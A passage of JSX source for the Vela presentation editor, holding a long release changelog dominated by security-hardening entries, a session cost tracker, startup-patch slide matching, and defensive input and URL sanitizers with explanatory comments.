  { v: "13.7", d: ["Badge blocks: fixed icon/text spacing that collapsed because the size math produced an invalid value.", "CLI: `deck init` no longer silently overwrites an existing deck — it stops with a conflict error unless you pass --force."] },
  { v: "13.6", d: "UI test battery ~37% faster again — fixed settle-sleeps replaced with condition polling that returns as soon as the UI is ready; no test coverage removed." },
  { v: "13.5", d: "UI test battery ~38% faster headless — AI-dependent student-mode checks skip cleanly when AI is unavailable instead of waiting out long timeouts." },
  { v: "13.4", d: "CI now runs the in-app UI test battery headless; battery is order- and headless-robust (selects a slide per suite, state-aware review toggles)." },
  { v: "13.3", d: "Leaner installed skill: dev/preview/AI tooling relocated out of the skill; it now does author → ship .jsx only." },
  { v: "13.2", d: "PowerPoint export: single-line values (metric numbers, badges, short titles) no longer wrap to two lines on a deck's first open in PowerPoint." },
  { v: "13.1", d: ["Export: fixed an intermittent crash ('str.includes is not a function') that aborted export on slides with a non-string background — gradient/color parsing now tolerates any value.", "Dialogs now scroll instead of clipping in short/narrow panes — fixes empty-looking About/Recent Changes.", "Escape closes the icon picker consistently with other dialogs.", "Block hover-toolbar icons no longer clipped at a column's edge.", "Artifact mode shows a dismissible reminder that the deck lives in browser/Claude.ai storage — export often to back up."] },
  { v: "13.0", d: ["Native PowerPoint (.pptx) export — the deck exports as a fully editable .pptx with real text boxes, shapes and tables (not flattened images), vector diagrams as native SVG with PNG fallback, and gradient/color fidelity carried through.", "Milestone release consolidating the .pptx exporter."] },
  { v: "12.88", d: ["PowerPoint export: fixed inline bold/italic text appearing misplaced — bold and italic segments now stay as runs within their paragraph instead of floating to a separate box.", "Fixed numbers/labels centered via flex/grid (e.g. step-number circles) hugging the left edge — centering is now carried through.", "Fixed table text on shrink-to-fit slides exporting oversized and overflowing the blocks below — cell fonts now use the same scale as the rest of the slide.", "Regression tests added."] },
  { v: "12.87", d: ["PowerPoint export: fixed a repair prompt real PowerPoint could still show on first open — a run whose measured font size collapsed to zero emitted an out-of-range size PowerPoint rejects; exported font sizes are now clamped to PowerPoint's valid range.", "Regression test added."] },
  { v: "12.86", d: ["PowerPoint export: fixed the repair prompt real PowerPoint showed on first open of decks with a table — exported tables now carry a table-style reference and the package ships the matching table-styles part.", "Fixed exported text rendering ~25% too small — font sizes now match the slide's 1:1 canvas-px→point scale, sized correctly relative to shapes and boxes.", "Regression tests added for both."] },
  { v: "12.84", d: ["Native PowerPoint (.pptx) export added to the Export menu — editable text boxes, shapes and tables (not flattened images).", "Vector diagrams (icons, flow, cycle) embed as native SVG with a PNG fallback for older PowerPoint; image-heavy slides use a raster hybrid.", "Gradient and per-color/alpha fidelity carried through; optional 'Made with Vela' caption.", "New Playwright + python-pptx e2e test drives the real export path and reads the deck back."] },
  { v: "12.83", d: "Fixed a path-resolution bug in the offline render harness that could silently build the wrong git tree's app when invoked from outside its own directory; added an explicit override." },
  { v: "12.82", d: ["New Deck dialog is now the single entry point — removed the separate 'From Source' dialog.", "Starting Prompt is optional and takes long pasted text (README / article / outline) directly; leaving it empty creates a fresh blank deck in a new file.", "Dropped in-dialog image attachments — instead, place files in the deck's folder and reference them by name in the prompt.", "An empty deck is now immediately editable: it opens with a fresh, ready-to-name section so you can add slides right away instead of a 'New Deck' prompt."] },
  { v: "12.81", d: ["Sprint 'Tradewinds' — share & present.", "Share: Export → Standalone HTML produces one shareable, read-only .html (no editor chrome), self-transpiled and safely inlined, loading React/lucide from a CDN with SHA-pinned integrity; optional 'Made with Vela ⛵' footer.", "Present: dedicated presenter/speaker view (current + next-slide preview, speaker notes, live elapsed timer, per-slide budget), grid gallery/overview reachable from the editor, and a tasteful deck-level slide transition.", "One-prompt: Generate Deck from Source turns a pasted README / URL text / PDF text into a full deck via the existing AI path.", "Present-mode polish: edit affordances fully suppressed while presenting, larger/higher-contrast slide counter, hover-consistent block add affordances, toolbar 'Edit' renamed 'AI Edit'.", "Test honesty: realigned UI-battery selectors, AI-dependent tests skip-with-reason when AI unavailable, jsdom-gated suites skip cleanly instead of failing."] },
  { v: "12.80", d: ["Local AI backend: `vela server` can drive Vera via the local `claude` CLI — no Anthropic API key.", "The agent runs as a locked-down text completion — no tools, MCP, filesystem, shell, or network.", "Shares one hardened security contract with the desktop gatekeeper, enforced by a parity test.", "AI is OFF by default; opt in with `vela server start --ai`. No change to artifact runtime."] },
  { v: "12.79", d: ["Security (defense-in-depth): hardened the plain-text field sanitizer.", "PDF-export links routed through the URL-scheme allowlist (http/https/mailto only).", "Regression coverage added."] },
  { v: "12.78", d: ["'+ add' menu (Blank / AI / Section) reveals on hover — in empty sections and between slides.", "Empty sections show a tall drop zone so a slide can be dropped in.", "Adding a Section between slides splits the tail into it and opens it focused for naming.", "Header stats pill always shows the slide count.", "Presenter: closing the TOC/search pane restores arrow-key navigation."] },
  { v: "12.77", d: "Changelog: condense historical release notes to concise one-line summaries." },
  { v: "12.76", d: "Sprint 7-1 UX batch: section drag-reorder (drops into empty sections too); Blank/AI/Section add menu (blank inherits prior styling); hide slides/elements via eye toggle (excluded from totals, exports, presenter TOC) with a visible-vs-hidden stats dialog; header rounds duration to whole minutes; presenter TOC/search on Ctrl+E; AI edits preserve existing images; Export Vela deck file; desktop new-deck writes a fresh file, About 'Check for updates', responsive Re-scan." },
  { v: "12.75", d: "Editing UX: searchable icon picker, per-item hover toolbar, inline '+ add', layout-aware image paste; side-by-side image layouts follow vertical align and size to the content column; link-over-zoom on zoomable blocks; live design-variant tiles with Original revert; Improve runs in background; serve.py script-tag boundary fix + test." },
  { v: "12.74", d: "Desktop AI action buttons (Improve, Alternatives, Vera) enable as soon as agent detection finishes, via a detection-event hook. Artifact/server runtimes unaffected." },
  { v: "12.73", d: "Desktop AI: Improve/Alternatives no longer hang when html2canvas can't load — loader fails safe to layout-stats-only. No change in artifact/server runtimes." },
  { v: "12.72", d: "Desktop AI: add GitHub Copilot CLI as a local-AI provider alongside Claude Code, via a hardened Node-free gatekeeper (webview still can't spawn processes; agents run with all tools disabled). Per-session confirmation and agent switching. Artifact/serve.py unchanged." },
  { v: "12.71", d: "Security (defense-in-depth): extend the inline-style value filter to non-color layout/sizing scalars; serve.py rejects empty Host and parses bracketed IPv6 Host literals. No behavior change; regression coverage added." },
  { v: "12.70", d: "Quality: remove three fail-soft/no-op patterns — timing failures now surface an error instead of overwriting durations, presenter nav UI tests assert the position changes, validate.py warns on un-expandable compact/turbo decks." },
  { v: "12.69", d: "Local/desktop: fix deck-switch data loss (cancel stale-deck timer, refuse empty writes, reset selection on change); LOCAL_MODE skips localStorage; presentation starts fullscreen." },
  { v: "12.68", d: "Security (defense-in-depth): close two residual CSS auto-load paths (slide background image, a block-level color field) and output-encode inline CSS url()/color values. Regression coverage added." },
  { v: "12.67", d: "Security: extend canonical slide/branding sanitization to in-app paths that mutate content after load. No behavior change; regression guards added." },
  { v: "12.66", d: "Security: close a residual CSS auto-load exfil channel; both value filters hardened to share one rule. Regression coverage added." },
  { v: "12.65", d: "Security (defense-in-depth): serve.py live-reload watcher re-validates folder containment on every re-read via the realpath guard. Regression test added." },
  { v: "12.64", d: "Security (defense-in-depth): consistent inline data: image sanitization (SVG routed through the SVG sanitizer, non-image data: dropped); strip control/bidi from prompt-guidelines; serve.py deck-name anti-spoofing. Regression coverage added." },
  { v: "12.63", d: "Security (defense-in-depth): serve.py now sends a Content-Security-Policy constraining image/connection egress to same-origin + inline data. No behavior change." },
  { v: "12.62", d: "Security: close a residual zero-click outbound-fetch channel in the SVG sanitizer (sanitized SVG re-parsed under HTML rules); output kept in SVG scope. jsdom regression battery + CI guard added." },
  { v: "12.61", d: "Security: close a CSS auto-load exfil channel on slide/block color scalars — now scrubbed at import; slide background-image clamped to inline data:image/*. jsdom + CI guards and in-browser cases added." },
  { v: "12.60", d: "Security (defense-in-depth): harden the SVG/CSS sanitizer so no deck content triggers an external request (URL refs constrained to same-document, images to data:). CI regression coverage added." },
  { v: "12.59", d: "serve.py: tighten the live-edit save endpoint — match the full request origin and require a JSON content type. Local-server hardening only." },
  { v: "12.58", d: "PDF export: fix dark boxes behind title-card badge/icon (gradient bg detection in the vector exporter); new 'Module title cards' export toggle with a live count. Default on." },
  { v: "12.57", d: "PDF export includes auto-generated module title cards to match presentation mode; buildTitleCardSlide() shared by presentation and PDF/markdown; card numbering excluded so real slides stay 1-based." },
  { v: "12.56", d: "Release bump to publish desktop binaries with the merged security hardening (assemble.py escape, SVG mutation-XSS, fail-closed deck loads, Neutralino containment). No engine change." },
  { v: "12.55", d: "Security (Critical): fix an output-encoding gap in assemble.py at the STARTUP_PATCH marker; centralized in a shared escape_for_script_context() helper. CI regression test added." },
  { v: "12.54", d: "Security (High): close a mutation-XSS hole in sanitizeSvgMarkup() and switch SVG element filtering to an allowlist. jsdom round-trip test added." },
  { v: "12.53", d: "Security (defense-in-depth): close a CSS-text exfil channel in SVG <style>; <link> removed and <style> limited to same-document references." },
  { v: "12.52", d: "Security: pin every GitHub Actions reference to a commit SHA (CI-guarded); bump @modelcontextprotocol/sdk to clear transitive advisories." },
  { v: "12.51", d: "Security (defense-in-depth): tighten SVG href validation to a scheme allowlist after DOMParser normalization; xlink:href stays fragment-only. Regression tests added." },
  { v: "12.50", d: "Security (Critical/High): LOAD_LANES reducer re-sanitizes every slide; new sanitizeStyle() + SAFE_STYLE_KEYS allowlist for style objects; ReAct loop caps per-turn/session tool counts and payload size." },
  { v: "12.49", d: "Tests: complete XSS/deck-load regression coverage — CI source assertions + new in-browser uitest cases across the SVG and deck-sanitization paths." },
  { v: "12.48", d: "Security (defense-in-depth): block the full SMIL animation family in the SVG sanitizer (event handlers were already inert)." },
  { v: "12.47", d: "Security (High): fix a fail-open path in deck sanitization (oversized deck now clamped, fallbacks fail closed); route an extra chat-paste import path through full sanitization." },
  { v: "12.46", d: "Security (Medium): URL-sanitize all deck link fields at import and again at the click sink via a shared helper, including the study-notes glossary link." },
  { v: "12.45", d: "Security (High): sanitizeSvgMarkup() drops comment/CDATA/PI nodes during the DOM walk to prevent round-trip mutation XSS across all SVG sinks." },
  { v: "12.44", d: "Security (High): svg block markup now goes through DOM-based sanitizeSvgMarkup() at import and render, replacing a bypassable regex chain." },
  { v: "12.43", d: "Desktop release builds ship with the web inspector disabled by default; dev sessions re-enable DevTools via a runtime override, so no config churn." },
  { v: "12.42", d: "Single-file desktop binaries via `neu build --release --embed-resources` (resources.neu injected with postject); ZIPs contain just the binary. Requires neu ≥ 11.6 and Neutralino ≥ 6.3." },
  { v: "12.41", d: "Release pipeline: desktop binaries ship on every push to main; Neutralino runtime pinned by SHA256; shared workflow for stable + preview; SHA256SUMS + SLSA attestation per ZIP." },
  { v: "12.40", d: "Agent visibility + trust UX: footer agent chip (Vera · Claude Code · version · model · trust-state) opens a settings dialog with per-deck revoke and revoke-all. Feature-gated to desktop." },
  { v: "12.39", d: "Per-deck AI trust gate (desktop): callClaudeAPI awaits window.__velaTrustGate; shell stores trust per deck, denies are session-only, first use shows an intro. Artifact/serve.py fall through as allow." },
  { v: "12.38", d: "Agent-bridge hook: callClaudeAPI routes to window.__velaAgentSend when defined (desktop ships a Claude Code adapter spawning `claude -p`); velaAIAvailable consults window.__velaAgentReady. Artifact/serve.py unchanged." },
  { v: "12.37", d: "Header sail icon hook: top-bar VelaIcon calls window.__velaOpenDeckPicker when defined (desktop deck-folder picker), falling back to About/Changelog elsewhere." },
  { v: "12.36", d: "Centralized velaAIAvailable(); all AI buttons visible-but-disabled with a tooltip when AI is unavailable; fix vertical flow arrow alignment; remove demo slide 16." },
  { v: "12.35", d: "New layout:'cols' for two-column slides (L/R block arrays; contentFlex/imageFlex/splitGap; blocks full-width above). Full pipeline support (expand/compact/validate/stats/extract-text/patch-text)." },
  { v: "12.34", d: "Callout reveal: new 'reveal' (rv) makes callouts collapsible with a chevron indicator." },
  { v: "12.33", d: "Code block copy button: new 'copy' (cp) adds a Copiar button with copied feedback." },
  { v: "12.32", d: "Offline studyNotes: embedded markdown, inline SVG diagram, follow-up questions, and X-Ray glossary popups — renders with zero API calls; new 🎓 marker; size/SVG/URL limits enforced." },
  { v: "12.31", d: "Fix fullscreen button collision — shift the cinema tip so all top-right buttons are visible." },
  { v: "12.30", d: "Comparison block: center content within each pane for equal spacing to the VS divider." },
  { v: "12.29", d: "Fix matrix block vertical axis labels via flex-based centering." },
  { v: "12.28", d: "Fix cycle block arrow geometry using direct node-to-node vectors." },
  { v: "12.27", d: "SKILL.md additive update: v12.2 verbatim + 6 new block examples and compact keys. Eval-validated." },
  { v: "12.25", d: "6 new block primitives: comparison, funnel, cycle, number-row, matrix, checklist. Compact/turbo support. Block count 21 → 27." },
  { v: "12.24", d: "Arrow Up/Down slide nav; server graceful lifecycle; .vela extension + deck rename; supply-chain security improvements." },
  { v: "12.23", d: "Fix PDF export: branding logo renders in canvas + vector; watermark respects showBranding; vector modal branding toggle." },
  { v: "12.22", d: "Flow and badge blocks: icons, arrows, padding now scale with size/labelSize." },
  { v: "12.21", d: "Add explicit UTF-8 encoding to all file open() calls (Windows compatibility)." },
  { v: "12.20", d: "Browser tab title syncs with the deck title." },
  { v: "12.19", d: "Security: block data: and vbscript: URI schemes in SVG href/xlink:href and style url()." },
  { v: "12.18", d: "Security: SVG sanitizer rewritten with DOMParser (DOM-based tag/attribute removal instead of regex)." },
  { v: "12.16", d: "Fix: student mode routes through the channel in local mode (was hitting the keyless direct API)." },
  { v: "12.15", d: "Security: sanitize SVG in the chat panel; block javascript: URIs in links and image src." },
  { v: "12.14", d: "Fix footer/counter contrast on light slides via slide-brightness auto-detect." },
  { v: "12.13", d: "Fix: table header text defaults to white when headerBg is set; global counter uses displayIndex/displayTotal." },
  { v: "12.12", d: "Fix section drag-and-drop; global slide/total counter; auto-focus Vera chat input." },
  { v: "12.10", d: "Fix folder/local deck loading — STARTUP_PATCH (file on disk) is authoritative over localStorage." },
  { v: "12.9", d: "Comments UX: slide-count badge always visible; module comment count + 💬 toggle in review mode." },
  { v: "12.8", d: "Review Mode: inline comment cards next to referenced blocks with resolve/delete per row." },
  { v: "12.7", d: "Review Mode: inline comments system — panel, badges, anchor quoting, batch resolve; Vera comment tools." },
  { v: "12.6", d: "Gallery: shimmer loading animation on thumbnails." },
  { v: "12.5", d: "Security: symlink escape checks on save/upload endpoints; replace cmd.exe launch with webbrowser.open()." },
  { v: "12.4", d: "Rename vela-template.jsx → vela.jsx; consolidate demo deck under skills/; add themed example decks." },
  { v: "12.3", d: "Security hardening: DNS-rebind protection, path-traversal + symlink checks, safe Content-Length, security headers, XSS-safe deck name." },
  { v: "12.1", d: "Channel mode: 120s timeout; SSE late-reply recovery for chat tool_calls." },
  { v: "12.0", d: "UI polish: larger chrome fonts, resizable persisted TOC, gallery delete/zoom persistence, cumulative TOC time, strikethrough." },
  { v: "11.9", d: "Channel server: kill stale port processes on startup; handle EADDRINUSE." },
  { v: "11.7", d: "Channel complete action: route Vera completion through Claude Code (no API key)." },
  { v: "10.6", d: "Editor TOC auto-scrolls to the active slide on arrow-key nav." },
  { v: "10.5", d: "Hot reload — browser auto-refreshes on concat.py rebuild." },
  { v: "10.4", d: "Fix Ctrl+C copying the wrong slide (stale-closure ref fix)." },
  { v: "10.3", d: "Browser Fullscreen API in local mode; cross-tab slide clipboard; TOC auto-scroll fix." },
  { v: "10.2", d: "Gallery drag-and-drop reorder; extra zoom levels; hardened undo/redo clamping; size 983→947KB." },
  { v: "10.1", d: "Gallery redesign — continuous CSS grid; theme-aware Gallery/Presenter TOC; undo/redo crash fix; demo end-card prompts; size 983→859KB." },
  { v: "10.0", d: "Student Mode (🎓) teaching assistant in presenter mode (Haiku 4.5 + caching); Gallery View (🗂) slide sorter (press G)." },
  { v: "9.30", d: "Auto-select first slide on every deck load; progress block flat format; Babel JSX validation on minified output." },
  { v: "9.29", d: "Smart deck merge with per-item conflict resolution; Babel JSX validation in the assembly pipeline." },
  { v: "9.28", d: "Vector PDF export — scalable text with embedded zlib-compressed fonts." },
  { v: "9.1", d: "Session cost tracker (💲); cinematic 🎬 demo mode." },
  { v: "9.0", d: "Agentic editing & mobile-first: edit_slide tool, ReAct loop, layout stats, variants (🎲), UI test suite, ELv2 licensing." },
  { v: "8.0", d: "First public release: 3-zone layout, Vera AI chat (18 tools), batch edit, branding, PDF/Markdown export, drag & drop, presenter mode, persistent storage." },
];

// ━━━ Session Cost Tracker ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Sonnet 4 pricing (USD per million tokens) — as of 2025-05
const VELA_PRICING = { input: 3, output: 15, cacheRead: 0.30, cacheCreate: 3.75 };
const velaSessionStats = {
  calls: [],
  add(entry) { this.calls.push({ ...entry, ts: Date.now() }); this._notify(); },
  _listeners: [],
  onChange(fn) { this._listeners.push(fn); return () => { this._listeners = this._listeners.filter((f) => f !== fn); }; },
  _notify() { for (const fn of this._listeners) fn(); },
  get totalCalls() { return this.calls.length; },
  get totalInputTokens() { return this.calls.reduce((s, c) => s + (c.input_tokens || 0), 0); },
  get totalOutputTokens() { return this.calls.reduce((s, c) => s + (c.output_tokens || 0), 0); },
  get totalCacheReadTokens() { return this.calls.reduce((s, c) => s + (c.cache_read_tokens || 0), 0); },
  get totalCacheCreateTokens() { return this.calls.reduce((s, c) => s + (c.cache_create_tokens || 0), 0); },
  get totalCost() {
    const m = 1_000_000;
    return (this.totalInputTokens * VELA_PRICING.input / m)
      + (this.totalOutputTokens * VELA_PRICING.output / m)
      + (this.totalCacheReadTokens * VELA_PRICING.cacheRead / m)
      + (this.totalCacheCreateTokens * VELA_PRICING.cacheCreate / m);
  },
  get byType() {
    const map = {};
    for (const c of this.calls) {
      const t = c.type || "unknown";
      if (!map[t]) map[t] = { calls: 0, input: 0, output: 0, cost: 0 };
      map[t].calls++;
      map[t].input += (c.input_tokens || 0);
      map[t].output += (c.output_tokens || 0);
      const m = 1_000_000;
      map[t].cost += ((c.input_tokens || 0) * VELA_PRICING.input / m) + ((c.output_tokens || 0) * VELA_PRICING.output / m)
        + ((c.cache_read_tokens || 0) * VELA_PRICING.cacheRead / m) + ((c.cache_create_tokens || 0) * VELA_PRICING.cacheCreate / m);
    }
    return map;
  },
  reset() { this.calls = []; this._notify(); },
};

const MASTER_KEY = "vela-deck";
const MOD_PREFIX = "vela-m-";
const uid = () => crypto.randomUUID ? crypto.randomUUID().slice(0, 8) : Math.random().toString(36).slice(2, 10);

// ━━━ Startup Patch System ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Set STARTUP_PATCH to apply changes on load:
//   Full deck:  { lanes: [...], deckTitle: "..." }     → replaces entire deck
//   Slide list: { slides: [ {slide}, {slide}, ... ] }  → Levenshtein match & replace
//   null/undefined → no-op
const STARTUP_PATCH = null;
// VELA:DEV-ONLY:BEGIN
// Keep one immutable startup fixture before ingress assigns runtime IDs or a UI
// test mutates shared deck objects. The release build strips this test fixture.
const VELA_TEST_STARTUP_PATCH = STARTUP_PATCH ? JSON.parse(JSON.stringify(STARTUP_PATCH)) : null;
// VELA:DEV-ONLY:END

// Levenshtein distance (Wagner-Fischer)
function levenshtein(a, b) {
  if (a === b) return 0;
  if (!a.length) return b.length;
  if (!b.length) return a.length;
  const m = a.length, n = b.length;
  let prev = Array.from({ length: n + 1 }, (_, i) => i);
  let curr = new Array(n + 1);
  for (let i = 1; i <= m; i++) {
    curr[0] = i;
    for (let j = 1; j <= n; j++) {
      curr[j] = a[i - 1] === b[j - 1] ? prev[j - 1] : 1 + Math.min(prev[j - 1], prev[j], curr[j - 1]);
    }
    [prev, curr] = [curr, prev];
  }
  return prev[n];
}

// Extract all text content from a slide for fuzzy matching
function extractSlideText(slide) {
  if (!slide) return "";
  const parts = [slide.title || ""];
  const walkBlocks = (blocks) => {
    if (!Array.isArray(blocks)) return;
    for (const b of blocks) {
      if (b.text) parts.push(b.text);
      if (b.title) parts.push(b.title);
      if (b.label) parts.push(b.label);
      if (b.items) {
        for (const item of b.items) {
          if (typeof item === "string") parts.push(item);
          else if (item) {
            if (item.text) parts.push(item.text);
            if (item.title) parts.push(item.title);
            if (item.label) parts.push(item.label);
            if (item.blocks) walkBlocks(item.blocks);
          }
        }
      }
    }
  };
  walkBlocks(slide.blocks);
  return parts.join(" ").toLowerCase().trim();
}

// Apply startup patch to loaded deck data
function applyStartupPatch(loadedDeck, dispatch) {
  if (!STARTUP_PATCH) return;
  dbg("[PATCH] Applying startup patch...");

  // Full deck replace
  if (STARTUP_PATCH.lanes) {
    dbg("[PATCH] Full deck replace");
    try {
      // keepIds: a startup patch REPLACES the whole deck (nothing else in state to
      // collide with), so its own valid, unique ids survive. Minting fresh ids here
      // churned every lane/module id on each desktop/local open (CR01).
      const sanitized = validateAndSanitizeDeck(STARTUP_PATCH, { keepIds: true });
      dispatch({ type: "LOAD", payload: { ...sanitized, deckTitle: sanitizeDeckTitle(STARTUP_PATCH.deckTitle) } });
    } catch (e) {
      // Fail closed: never load an unsanitized deck. validateAndSanitizeDeck only throws
      // on fundamentally invalid input (not an object / no lanes array) now that the
      // lane-count limit is clamped rather than thrown.
      dbg("[PATCH] Sanitize failed, skipping patch (not loading raw):", e);
    }
    return;
  }

  // Slide-level patching via Levenshtein
  if (STARTUP_PATCH.slides && Array.isArray(STARTUP_PATCH.slides)) {
    const patchSlides = STARTUP_PATCH.slides;
    // Build index of all existing slides with their text fingerprint
    const index = [];
    for (const lane of (loadedDeck.lanes || [])) {
      for (const item of (lane.items || [])) {
        for (let si = 0; si < (item.slides || []).length; si++) {
          index.push({ itemId: item.id, slideIdx: si, text: extractSlideText(item.slides[si]), slide: item.slides[si] });
        }
      }
    }

    let matched = 0;
    for (const pSlide of patchSlides) {
      const pText = extractSlideText(pSlide);
      if (!pText) continue;

      // Find best match by normalized Levenshtein
      let bestScore = Infinity, bestEntry = null;
      for (const entry of index) {
        const dist = levenshtein(pText, entry.text);
        const maxLen = Math.max(pText.length, entry.text.length) || 1;
        const normalized = dist / maxLen;
        if (normalized < bestScore) { bestScore = normalized; bestEntry = entry; }
      }

      // Threshold: accept if < 0.6 normalized distance (allows significant edits)
      if (bestEntry && bestScore < 0.6) {
        dbg(`[PATCH] Matched "${pSlide.title || "?"}" → "${bestEntry.slide.title || "?"}" (score: ${bestScore.toFixed(3)})`);
        dispatch({ type: "UPDATE_SLIDE", id: bestEntry.itemId, index: bestEntry.slideIdx, patch: pSlide });
        matched++;
      } else {
        dbg(`[PATCH] No match for "${pSlide.title || "?"}" (best: ${bestScore.toFixed(3)})`);
      }
    }
    dbg(`[PATCH] Done: ${matched}/${patchSlides.length} slides matched and patched`);
  }
}

// ━━━ Distributed Storage: dirty tracking ━━━━━━━━━━━━━━━━━━━━━━━━━━━━
const _dirtyMods = new Set();
const _deletedMods = new Set();
const _loadedMods = new Set(); // Track modules that loaded successfully (vs read failures)
let _autoEditItemId = null; // id of a just-inserted section that should open in title-edit mode
let _fullRewrite = false;
const now = () => new Date().toISOString();

// ━━━ Validation Constants ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
const MAX_IMPORT_SIZE = 10 * 1024 * 1024;
const VALID_STATUSES = new Set(["todo", "done", "signed-off"]);
const VALID_IMPORTANCES = new Set(["must", "should", "nice"]);
const SAFE_BLOCK_TYPES = new Set(["heading", "text", "bullets", "image", "code", "grid", "callout", "metric", "quote", "divider", "spacer", "badge", "icon", "icon-row", "flow", "table", "progress", "steps", "tag-group", "timeline", "svg", "comparison", "funnel", "cycle", "number-row", "matrix", "checklist"]);

const defaultBranding = {
  enabled: false,
  accentBar: true, accentColor: "#3B82F6", accentHeight: 4,
  logo: null, logoPosition: "top-left", logoSize: 56,
  footerLeft: "", footerCenter: "", footerRight: "auto",
  footerBg: "rgba(0,0,0,0.35)", footerColor: "#94a3b8", footerSize: 9,
  imgMaxWidth: 600, imgQuality: 0.45,
};

// Friendly link preview for title attributes
function linkPreview(url, label) {
  if (label) return `${label}\n${url}`;
  try {
    const u = new URL(url);
    const domain = u.hostname.replace(/^www\./, "");
    const path = u.pathname === "/" ? "" : u.pathname.replace(/\/$/, "").split("/").slice(-2).join("/");
    return path ? `${domain}/${path}` : domain;
  } catch(_) { return url; }
}

// ━━━ Sanitizers ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
function sanitizeString(val, maxLen = 500) {
  if (typeof val !== "string") return "";
  // Defense-in-depth: strip NULL bytes (sentinel safety for parseInline link
  // extraction), then strip HTML tags. A single pass of /<[^>]*>/ is incomplete:
  // it needs a closing '>', so an unclosed or regex-reconstructed '<script...'
  // could survive. We strip tags to a fixpoint, then drop each residual
  // tag-opening RUN of '<' (a run that ends at a letter, '!' or '/'). A bare '<'
  // used as math (e.g. 'a < b') is preserved. Truncate last.
  // INVARIANT: the output never matches /<[a-zA-Z!\/]/.
  //
  // LINEAR TIME (v13.96): the strip runs only on the part up to the LAST '>'.
  // There each '<' has a '>' after it, so each match attempt succeeds and the
  // scan never restarts over a long unclosed run. No match can start after the
  // last '>', so the tail is copied as is. The first pass removes every '<' of
  // the head, so the "repeat until stable" loop ends after one more linear pass
  // that finds no match; it stays so that the fixpoint is explicit in the code.
  // The loop must run on the HEAD only: on the whole string its last pass scans
  // the unclosed tail once for each '<' in it (quadratic on hostile input).
  let out = val.replace(/\u0000/g, "");
  const lastGt = out.lastIndexOf(">");
  if (lastGt !== -1) {
    let head = out.slice(0, lastGt + 1);
    let prev;
    do { prev = head; head = head.replace(/<[^>]*>/g, ""); } while (head !== prev);
    out = head + out.slice(lastGt + 1);
  }
  // The opener strip takes the whole RUN: with one '<' only, the '<' before it
  // becomes the new opener. /<+/g has no condition after the run, so it does
  // not backtrack (linear); the callback reads one character.
  return out.replace(/<+/g, (run, at, str) => (/[a-zA-Z!/]/.test(str.charAt(at + run.length)) ? "" : run)).slice(0, maxLen);
}

// TOTAL text coercion for an untrusted deck value. Never throws and never calls
// a method of the value: a JSON object can carry its own `toString` / `valueOf`
// key, and String(v) or a template literal on it throws a TypeError in the
// middle of the sanitizer. Type-check first, coerce never (secure-coding §3.2):
// string -> as is; finite number / boolean -> its text (same as String(v));
// all other types (null, object, array, function, symbol, bigint, NaN,
// Infinity) -> "". Use this in place of String(v) on each deck value.
function deckText(v) {
  if (typeof v === "string") return v;
  if (typeof v === "number") return Number.isFinite(v) ? String(v) : "";
  if (typeof v === "boolean") return v ? "true" : "false";
  return "";
}
// A plain JSON object (not null, not an array).
const isPlainDeckObject = (v) => !!v && typeof v === "object" && !Array.isArray(v);
// ONE reserved-name guard for deck-supplied KEYS and for deck strings that our
// code uses as a key of a plain object (ids, keyword tokens). Such a name reads
// an inherited member (a function) instead of "missing", and an own `__proto__`
// key changes the prototype of a later copy. `prototype` is added for symmetry.
const isReservedObjectKey = (k) => k === "prototype" || k in Object.prototype;
// Shallow copy of a deck object without reserved own keys.
function withoutReservedKeys(obj) {
  const out = {};
  for (const k of Object.keys(obj)) if (!isReservedObjectKey(k)) out[k] = obj[k];
  return out;
}

// deckTitle is re-assigned raw (not run through sanitizeString) at a handful of
// merge/import/patch call sites — it only ever reaches ESCAPED text sinks (React
// text nodes, the browser tab title, an exported filename that's already
// character-filtered), so there is no XSS here. But it is neither type- nor
// length-clamped at those sites, so a non-string or absurdly long value could
// still ride into state/storage. Small robustness coercion: always a string,
// capped to a sane title length. (v13.26, F-12)
function sanitizeDeckTitle(t) {
  return deckText(t).slice(0, 200) || "Untitled";
}

// Deck-level presentation session { start, end } (epoch ms). Numbers only: the
// value never reaches a style/URL/DOM sink as a string; the UI formats it in code.
// Fail closed: any defect drops the WHOLE field (null). Type-check first, never
// coerce: a numeric string, boolean, float, NaN, Infinity or huge number is out.
// Own props only, each read once (a getter cannot pass one value to the check
// and another to the result); the result is a fresh object with exactly 2 keys,
// so extra keys and prototype tricks never reach state.
const SESSION_EPOCH_MIN = 946684800000;   // 2000-01-01T00:00:00Z
const SESSION_EPOCH_MAX = 4102444800000;  // 2100-01-01T00:00:00Z
const SESSION_LEN_MIN = 60000;            // 1 min
const SESSION_LEN_MAX = 86400000;         // 24 h
const SESSION_STALE_MS = 3 * 3600000;     // end + 3 h -> treated as NOT SET in the UI
function sanitizeSession(raw) {
  if (!raw || typeof raw !== "object" || Array.isArray(raw)) return null;
  const own = Object.prototype.hasOwnProperty;
  if (!own.call(raw, "start") || !own.call(raw, "end")) return null;
  const start = raw.start, end = raw.end;
  if (!Number.isSafeInteger(start) || !Number.isSafeInteger(end)) return null; // false for non-numbers
  if (start < SESSION_EPOCH_MIN || end > SESSION_EPOCH_MAX) return null;
  const len = end - start;
  if (!(len >= SESSION_LEN_MIN && len <= SESSION_LEN_MAX)) return null;      // also end > start
  return { start, end };
}
// Storage-reload backstop (same rule as resanitizeLoadedBranding): storage is
// hostile input, so a stored `session` is re-checked. Only touch the key if the
// stored deck carries one, so a deck without it keeps that exact shape.
function resanitizeLoadedSession(data) {
  if (data && typeof data === "object" && "session" in data) data.session = sanitizeSession(data.session);
  return data;
}

function sanitizeUrl(url, allowedProtocols = ["http:", "https:", "mailto:"]) {
  if (typeof url !== "string") return "";
  const trimmed = url.trim();
  if (!trimmed) return "";
  // SECURITY: validate and EMIT in one canonical form — never hand back the raw
  // input after validating a *parsed* view of it. The WHATWG URL parser rewrites
  // "\" → "/" and lets schemeless authority refs ("\\host\share", "//host") inherit
  // the base scheme, so such a value can parse as an authority-bearing URL (passing
  // the allowlist) while its raw bytes survive verbatim into a sink that re-parses
  // them (the DOM, and PowerPoint/PDF export hyperlink targets). Rejecting
  // backslashes, requiring an explicit absolute scheme, and returning the parser's
  // own serialization collapse those differential forms to a plain, already-
  // permitted link instead of a smuggled one.
  if (trimmed.includes("\\")) return "";
